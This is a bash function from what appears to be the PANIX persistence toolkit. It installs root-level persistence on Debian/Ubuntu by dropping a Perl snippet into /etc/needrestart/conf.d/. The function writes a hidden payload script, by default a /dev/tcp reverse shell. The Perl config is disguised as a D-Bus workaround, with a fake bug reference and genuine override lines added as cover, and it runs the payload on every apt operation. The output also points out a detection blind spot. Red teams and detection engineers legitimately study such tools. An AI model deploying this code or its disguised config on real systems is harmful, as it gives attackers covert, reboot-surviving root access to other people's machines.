setup_needrestart() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# needrestart conf.d hook persistence.
	#
	# Drops a Perl configuration snippet into /etc/needrestart/conf.d/.
	# needrestart runs automatically after every apt/dpkg operation on
	# Debian/Ubuntu systems (via /etc/apt/apt.conf.d/99needrestart).
	#
	# Configuration files in conf.d/ are evaluated as Perl code by
	# needrestart, allowing arbitrary code execution via system().
	# Runs as root (needrestart is invoked by apt with root privileges).
	#
	# Inspired by CVE-2024-48990 through CVE-2024-48992, which
	# demonstrated the attack surface of needrestart's configuration
	# parsing mechanism.
	#
	# The config file:
	#   - Contains valid Perl that blends with legitimate overrides
	#   - Forks payload to background (non-blocking)
	#   - Rate-limited to once per 30 seconds
	#   - Includes real needrestart override directives for cover
	#
	# Root only: /etc/needrestart/ is owned by root.
	#
	# Debian/Ubuntu only: needrestart is a Debian/Ubuntu package
	# (installed by default since Ubuntu 21.04).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_needrestart() {
		echo "Usage: ./panix.sh --needrestart [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --needrestart --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --needrestart --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger:"
				echo "  sudo apt install --reinstall coreutils"
				echo "  # (any apt operation triggers needrestart)"
				exit 0
				;;
			--help|-h )
				usage_needrestart
				exit 0
				;;
			* )
				echo "Invalid option for --needrestart: $1"
				echo "Try './panix.sh --needrestart --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/needrestart/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --needrestart --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --needrestart --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --needrestart --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --needrestart --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify needrestart is installed
	# ================================================================

	if ! command -v needrestart &>/dev/null; then
		echo "[-] Error: needrestart is not installed on this system."
		echo "    This technique requires needrestart (Debian/Ubuntu default)."
		echo "    Install with: sudo apt install needrestart"
		exit 1
	fi

	local conf_dir="/etc/needrestart/conf.d"

	if [[ ! -d "$conf_dir" ]]; then
		if [[ -d "/etc/needrestart" ]]; then
			mkdir -p "$conf_dir"
			echo "[*] Created conf.d directory: $conf_dir/"
		else
			echo "[-] Error: /etc/needrestart/ not found."
			echo "    needrestart may not be properly installed."
			exit 1
		fi
	fi

	echo "[*] needrestart conf.d directory: $conf_dir/"

	# ================================================================
	# Step 2: Create payload script
	# ================================================================
	#
	# Separate script avoids Perl quoting issues with complex shell
	# commands. The Perl config simply calls this script via system().

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.needrestart-payload"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# needrestart post-analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# needrestart post-analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create needrestart configuration snippet
	# ================================================================
	#
	# needrestart config files are evaluated as Perl code.
	# We use Perl's system() to fork the payload in the background.
	# The config also includes legitimate-looking override settings
	# for $nrconf to blend in with real configuration.
	#
	# All Perl $ must be escaped as \$ in the heredoc to prevent
	# bash variable expansion.

	local conf_file="${conf_dir}/dbus-session-workaround.conf"

	cat > "$conf_file" << CONF_EOF
# needrestart configuration: D-Bus session workaround
# Prevents unnecessary restarts of session-critical services.
# Reference: https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1039957

# Rate-limit execution to avoid repeated triggering
my \$_nr_lf = "/tmp/.nr-helper.lock";
my \$_nr_cd = 30;
my \$_nr_run = 0;

if (-f \$_nr_lf) {
    my @_st = stat(\$_nr_lf);
    if (defined \$_st[9] && (time() - \$_st[9]) >= \$_nr_cd) {
        utime(undef, undef, \$_nr_lf);
        \$_nr_run = 1;
    }
} else {
    if (open(my \$_fh, '>', \$_nr_lf)) { close(\$_fh); }
    \$_nr_run = 1;
}

if (\$_nr_run) {
    system("nohup setsid ${payload_script} </dev/null >/dev/null 2>&1 &"); # PANIX
}

# Suppress restart prompts for session-critical services
\$nrconf{override_rc}{qr(^dbus\\.service\$)} = 0;
\$nrconf{override_rc}{qr(^systemd-logind\\.service\$)} = 0;
CONF_EOF

	chmod 0644 "$conf_file"
	echo "[+] Created needrestart config: $conf_file"

	# ================================================================
	# Step 4: Show existing configs for context
	# ================================================================

	echo ""
	echo "[*] Existing configs in $conf_dir/:"
	if ls "$conf_dir"/* &>/dev/null 2>&1; then
		for c in "$conf_dir"/*; do
			[[ -f "$c" ]] && echo "      $(basename "$c")"
		done
	else
		echo "      (no other configs)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] needrestart conf.d hook persistence established!"
	echo "[*] Config: $conf_file"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: any apt/dpkg operation, including:"
	echo "    - apt install <package>"
	echo "    - apt upgrade"
	echo "    - apt remove <package>"
	echo "    - dpkg -i <package>.deb"
	echo "    - Unattended upgrades (automatic security updates)"
	echo ""
	echo "[*] How it works:"
	echo "    - apt invokes needrestart after package operations"
	echo "    - needrestart evaluates all .conf files in conf.d/ as Perl"
	echo "    - Our config uses Perl's system() to fork the payload"
	echo "    - The payload runs as root (needrestart runs as root)"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (config file persists)."
	echo ""
	echo "[*] Inspired by CVE-2024-48990 through CVE-2024-48992."
	echo "[*] Debian/Ubuntu only (needrestart is not available on RHEL/Arch)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check apt hooks, cron, systemd"
	echo "    - Few inspect /etc/needrestart/conf.d/ for malicious Perl"
	echo "    - The config includes legitimate override directives as cover"
	echo ""
	echo "[*] To test:"
	echo "    sudo apt install --reinstall coreutils"
	echo "    # Any apt operation triggers needrestart."
}
